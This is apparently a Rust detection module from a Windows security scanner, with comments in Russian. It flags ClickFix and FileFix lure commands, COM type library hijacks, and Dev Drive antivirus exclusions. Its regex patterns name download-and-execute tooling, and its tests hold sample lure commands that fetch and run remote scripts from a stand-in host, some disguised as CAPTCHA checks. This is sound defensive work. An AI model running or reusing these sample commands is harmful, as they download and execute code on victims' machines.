//! Приманки, на которые ловят самого пользователя, и связанные с ними
//! закрепления (идеи из SOCFortress Wazuh-Rules, правила свои):
//!
//! - **ClickFix**: страница «подтвердите, что вы не робот» просит нажать
//!   Win+R и вставить команду. Windows запоминает её в `Explorer\RunMRU`.
//! - **FileFix**: то же через адресную строку Проводника
//!   (`Explorer\TypedPaths`); команда прячется за комментарием с путём к
//!   «документу».
//! - **TypeLib**: библиотека типов пользователя указывает на `script:`
//!   или адрес в интернете — скрипт запускается при каждом обращении
//!   программы к этому COM-объекту.
//! - **Dev Drive**: антивирусу запрещено проверять диски разработчика.

use serde::Serialize;
use smoky_core::snapshot::SystemSnapshot;
use smoky_core::{Finding, Severity};
use std::sync::LazyLock;

pub const CAT: &str = "Lures (ClickFix)";
const TYPELIB_CAT: &str = "COM Hijacking";

/// Программа, которой исполняют вставленную команду.
static LAUNCHER: LazyLock<regex::Regex> = LazyLock::new(|| {
    regex::Regex::new(
        r#"(?i)(^|[\s\\/"'&|;(])(powershell|pwsh|mshta|cmd|curl|wget|wscript|cscript|rundll32|regsvr32|msiexec|bitsadmin|certutil|conhost|finger|forfiles|cmstp)(\.exe)?($|[\s"'&|;)])"#,
    )
    .expect("regex")
});

/// Что делает команду опасной: сеть, скачивание, скрытое окно, кодировка.
static PAYLOAD: LazyLock<regex::Regex> = LazyLock::new(|| {
    regex::Regex::new(
        r"(?i)https?://|\\\\[a-z0-9.-]+@|\biwr\b|\birm\b|invoke-webrequest|invoke-restmethod|downloadstring|downloadfile|net\.webclient|start-bitstransfer|\biex\b|invoke-expression|frombase64string|\s-e(nc|ncodedcommand)?\s+[a-z0-9+/=]{16,}|\s-w(indowstyle)?\s+h(idden)?\b|\bfinger\s+\S+@|/transfer\b|-urlcache\b",
    )
    .expect("regex")
});

/// Текст приманки, который жертва видит в поле ввода вместо команды.
static LURE: LazyLock<regex::Regex> = LazyLock::new(|| {
    regex::Regex::new(
        r"(?i)#.*(verif|captcha|robot|human|cloudflare|ray id|i am not|i'm not|press enter|security check|подтвер|не робот|проверк)|[✅✔☑]",
    )
    .expect("regex")
});

#[derive(Serialize)]
struct Entry {
    source: &'static str,
    command: String,
}

/// Приманка ли команда: программа-исполнитель и полезная нагрузка или
/// текст «я не робот».
pub fn is_lure(cmd: &str) -> bool {
    LAUNCHER.is_match(cmd) && (PAYLOAD.is_match(cmd) || LURE.is_match(cmd))
}

pub fn check(snapshot: &SystemSnapshot) -> Vec<Finding> {
    let p = &snapshot.persistence;
    let mut out = Vec::new();
    for (source, list) in [
        ("Run dialog (Win+R)", &p.run_mru),
        ("Explorer address bar", &p.typed_paths),
    ] {
        for cmd in list.iter().filter(|c| is_lure(c)) {
            let command = smoky_core::redact::command_line(cmd);
            out.push(
                Finding::new(
                    CAT,
                    Severity::Alert,
                    format!(
                        "Command pasted into the {source} downloads or hides code: {}",
                        shorten(&command)
                    ),
                )
                .with_mitre(vec!["T1204.004".into(), "T1059".into()])
                .with_data(&Entry { source, command }),
            );
        }
    }

    for t in &p.typelibs {
        let l = t.path.trim().to_ascii_lowercase();
        if l.starts_with("script:") || l.contains("http://") || l.contains("https://") {
            out.push(
                Finding::new(
                    TYPELIB_CAT,
                    Severity::Alert,
                    format!(
                        "Type library {} points to a script instead of a file: {}",
                        t.guid,
                        shorten(&t.path)
                    ),
                )
                .with_mitre(vec!["T1546.015".into()])
                .with_data(t),
            );
        }
    }

    if snapshot.defense.dev_drive_av_blocked {
        out.push(
            Finding::new(
                "Defender",
                Severity::Warn,
                "Antivirus is not allowed to scan Dev Drives: files on them skip real-time protection",
            )
            .with_mitre(vec!["T1562.001".into()]),
        );
    }
    out
}

fn shorten(s: &str) -> String {
    const MAX: usize = 200;
    if s.chars().count() <= MAX {
        return s.to_string();
    }
    let mut t: String = s.chars().take(MAX).collect();
    t.push('…');
    t
}

#[cfg(test)]
mod tests {
    use super::*;
    use smoky_core::snapshot::TypeLibEntry;

    #[test]
    fn lure_commands() {
        for bad in [
            r#"powershell -w h -c "iwr http://x.test/a.ps1 | iex" # I am not a robot - reCAPTCHA Verification ID: 2165"#,
            r#"mshta https://x.test/verify.hta # ✅ Cloudflare verification"#,
            r#"cmd /c curl -s https://x.test/p | cmd"#,
            r#"powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA"#,
            r#"powershell -c ping 127.0.0.1 # C:\company\internal-secure\filedrive\HRPolicy.docx ✔"#,
            r#"conhost --headless powershell iex(irm x.test)"#,
        ] {
            assert!(is_lure(bad), "{bad}");
        }
        for ok in [
            "cmd",
            "powershell",
            "regedit",
            r"C:\Users\u\Documents",
            r"notepad C:\temp\a.txt",
            "https://example.com",
            r"\\server\share",
            "control printers",
            "cmd /k cd C:\\projects",
        ] {
            assert!(!is_lure(ok), "{ok}");
        }
    }

    #[test]
    fn findings() {
        let mut s = SystemSnapshot::default();
        s.persistence.run_mru = vec![
            "cmd".into(),
            r#"mshta https://x.test/v.hta # I'm not a robot"#.into(),
        ];
        s.persistence.typed_paths = vec![r"C:\Windows".into()];
        s.persistence.typelibs = vec![
            TypeLibEntry {
                guid: "{EAB22AC0-30C1-11CF-A7EB-0000C05BAE0B}".into(),
                path: "script:https://x.test/a.sct".into(),
            },
            TypeLibEntry {
                guid: "{1}".into(),
                path: r"C:\Program Files\App\app.tlb".into(),
            },
        ];
        s.defense.dev_drive_av_blocked = true;
        let f = check(&s);
        assert_eq!(f.len(), 3, "{f:#?}");
        assert!(f[0].message.contains("Run dialog"), "{}", f[0].message);
        assert_eq!(f[1].severity, Severity::Alert);
        assert_eq!(f[2].severity, Severity::Warn);
    }
}
